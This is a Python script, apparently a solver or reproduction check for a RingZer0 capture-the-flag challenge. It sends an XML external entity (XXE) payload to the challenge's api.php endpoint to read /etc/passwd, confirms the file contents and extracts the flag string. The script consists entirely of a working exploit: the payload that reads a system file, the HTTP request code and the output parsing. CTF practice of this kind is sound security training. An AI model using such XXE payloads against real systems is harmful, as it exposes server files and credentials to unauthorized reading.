#!/usr/bin/env python3
import argparse
import http.client
import re
from urllib.parse import urlencode, urlparse

BASE = "http://challenges.ringzer0ctf.com:10085/"


def fetch_passwd():
    xml = '<!DOCTYPE x [<!ENTITY xxe SYSTEM "/etc/passwd">]><date>&xxe;</date>'
    body = urlencode({"xml": xml})
    p = urlparse(BASE)
    conn = http.client.HTTPConnection(p.hostname, p.port, timeout=10)
    conn.request("POST", "/api.php?xml", body=body, headers={"Content-Type": "application/x-www-form-urlencoded"})
    resp = conn.getresponse()
    data = resp.read().decode("utf-8", "replace")
    conn.close()
    if resp.status != 200:
        raise SystemExit(f"unexpected HTTP status {resp.status}")
    return data


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--nonce", required=True)
    args = ap.parse_args()
    data = fetch_passwd()
    if "nobody:x:65534:65534:" not in data:
        raise SystemExit("XXE reproduction failed: passwd marker missing")
    flags = re.findall(r"FLAG-[A-Za-z0-9_-]+", data)
    if len(flags) != 1:
        raise SystemExit(f"expected one flag, got {flags!r}")
    print(f"NONCE={args.nonce}")
    print(f"FLAG={flags[0]}")


if __name__ == "__main__":
    main()
